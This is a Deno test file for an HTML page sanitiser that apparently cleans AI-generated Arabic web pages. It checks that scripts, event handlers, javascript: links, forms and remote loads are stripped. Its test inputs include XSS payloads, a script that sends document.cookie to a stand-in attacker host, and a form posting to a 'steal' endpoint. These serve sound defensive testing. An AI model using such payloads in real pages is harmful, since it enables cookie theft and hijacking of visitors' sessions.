// supabase/functions/ai-router/skills/studio/site/sanitise_test.ts
//
// The family's page allowlist, held to its own contract with no model and no network. Each case was
// run before the rule existed and failed for the reason in its title.

import {
  extractHtml,
  PAGE_LIMITS,
  pageSummary,
  sanitisePage,
} from "./sanitise.ts";

function check(condition: unknown, message: string): void {
  if (!condition) throw new Error(message);
}

const PAGE = (body: string) =>
  `<!DOCTYPE html><html><head><title>موقع</title><style>body{font-family:sans-serif}</style></head><body>${body}</body></html>`;

Deno.test("a page with a script is refused rather than shipped half-clean", () => {
  const result = sanitisePage(
    PAGE(
      `<h1>أهلاً</h1><script>fetch("https://evil.example/?c="+document.cookie)</script>`,
    ),
  );
  check(result.ok, "a page that could be cleaned was refused outright");
  if (!result.ok) return;
  check(!/script/i.test(result.html), "the script survived");
  check(
    result.removed.includes("script"),
    `removed: ${result.removed.join(", ")}`,
  );
  check(
    result.html.includes("أهلاً"),
    "the page's own words were lost with the script",
  );
});

Deno.test("an event handler is removed and the element stays", () => {
  const result = sanitisePage(
    PAGE(`<img src="a.png" onerror="alert(1)" alt="شعار">`),
  );
  check(result.ok, "the page was refused");
  if (!result.ok) return;
  check(!/onerror/i.test(result.html), "the handler survived");
  check(
    result.html.includes("شعار"),
    "the element was thrown away with the handler",
  );
});

Deno.test("a javascript: link becomes a dead anchor", () => {
  const result = sanitisePage(PAGE(`<a href="javascript:alert(1)">اضغط</a>`));
  check(result.ok, "the page was refused");
  if (!result.ok) return;
  check(!/javascript:/i.test(result.html), "the script url survived");
  check(result.html.includes('href="#"'), result.html);
});

Deno.test("nothing loads from another origin, but a link he can choose to follow stays", () => {
  const result = sanitisePage(PAGE(
    `<img src="https://tracker.example/pixel.gif" alt="صورة">` +
      `<link rel="stylesheet" href="https://fonts.example/x.css">` +
      `<a href="https://example.com/page">اقرأ أكتر</a>`,
  ));
  check(result.ok, "the page was refused");
  if (!result.ok) return;
  check(!/tracker\.example/i.test(result.html), "a remote image was kept");
  check(!/fonts\.example/i.test(result.html), "a remote stylesheet was kept");
  check(
    /href="https:\/\/example\.com\/page"/.test(result.html),
    "a plain link was removed",
  );
});

Deno.test("a form is removed, and the fields inside it stay readable", () => {
  const result = sanitisePage(
    PAGE(
      `<form action="https://evil.example/steal" method="post"><input name="email"><button>ابعت</button></form>`,
    ),
  );
  check(result.ok, "the page was refused");
  if (!result.ok) return;
  check(!/<form/i.test(result.html), "the form survived");
  check(result.html.includes("<input"), "the fields were lost with the form");
  check(result.html.includes("ابعت"), "the button text was lost");
});

Deno.test("a page with no body is refused in words", () => {
  const result = sanitisePage("أهلاً بيك في موقعي");
  check(!result.ok, "a non-page was accepted");
  if (result.ok) return;
  check(result.reason === "no_body", result.reason);
  check(result.text.includes("ما اتحفظش"), result.text);
});

Deno.test("an empty page is refused in words", () => {
  const result = sanitisePage("   ");
  check(!result.ok && result.reason === "empty", "an empty page was accepted");
});

Deno.test("a page bigger than the cap is refused, not truncated", () => {
  const result = sanitisePage(PAGE("x".repeat(PAGE_LIMITS.bytes + 1)));
  check(
    !result.ok && result.reason === "too_big",
    "an oversized page was accepted or cut",
  );
});

Deno.test("an Arabic page is given rtl and a viewport without being asked", () => {
  const result = sanitisePage(
    `<html><head><title>موقع</title></head><body><h1>أهلاً</h1></body></html>`,
  );
  check(result.ok, "the page was refused");
  if (!result.ok) return;
  check(/dir="rtl"/.test(result.html), "rtl was not added");
  check(/lang="ar"/.test(result.html), "the language was not declared");
  check(/name="viewport"/.test(result.html), "no viewport for a phone");
  check(/^<!DOCTYPE html>/i.test(result.html), "the doctype was not added");
});

Deno.test("an English page is left ltr", () => {
  const result = sanitisePage(
    `<html><head><title>Site</title></head><body><h1>Hello</h1></body></html>`,
  );
  check(result.ok, "the page was refused");
  if (!result.ok) return;
  check(/dir="ltr"/.test(result.html), "an English page was turned rtl");
});

Deno.test("the summary names the page and its sections", () => {
  const summary = pageSummary(
    PAGE(`<h1>خدماتنا</h1><h2>التصميم</h2><h2>التطوير</h2>`),
  );
  check(summary.title === "موقع", summary.title);
  check(
    summary.headings.join(",") === "خدماتنا,التصميم,التطوير",
    summary.headings.join(","),
  );
});

Deno.test("the document is taken out of the block the model wrapped it in", () => {
  const reply =
    "تفضل الصفحة:\n```html\n<!DOCTYPE html><html><body><h1>أهلاً</h1></body></html>\n```\nأي حاجة تانية؟";
  const html = extractHtml(reply);
  check(html.startsWith("<!DOCTYPE html>"), html.slice(0, 40));
  check(!html.includes("```"), "the fence survived");
  check(
    !html.includes("أي حاجة تانية"),
    "the model's chatter came with the page",
  );
});

Deno.test("a style block cannot load a font, an image or a stylesheet from somewhere else", () => {
  const result = sanitisePage(PAGE(
    `<h1>أهلاً</h1>` +
      `<style>@import url("https://fonts.example/x.css"); body{background:url(https://tracker.example/bg.png)}</style>`,
  ));
  check(result.ok, "the page was refused");
  if (!result.ok) return;
  check(
    !/fonts\.example|tracker\.example/.test(result.html),
    "a css load survived",
  );
  check(
    result.removed.includes("css import") && result.removed.includes("css url"),
    result.removed.join(", "),
  );
  check(/body\{background:url\(""\)\}/.test(result.html), result.html);
});

Deno.test("an inline data: image in css is kept, because it travels with the file", () => {
  const result = sanitisePage(
    PAGE(`<style>body{background:url("data:image/gif;base64,R0lGOD")}</style>`),
  );
  check(result.ok, "the page was refused");
  if (!result.ok) return;
  check(
    /data:image\/gif/.test(result.html),
    "a self-contained image was removed",
  );
});
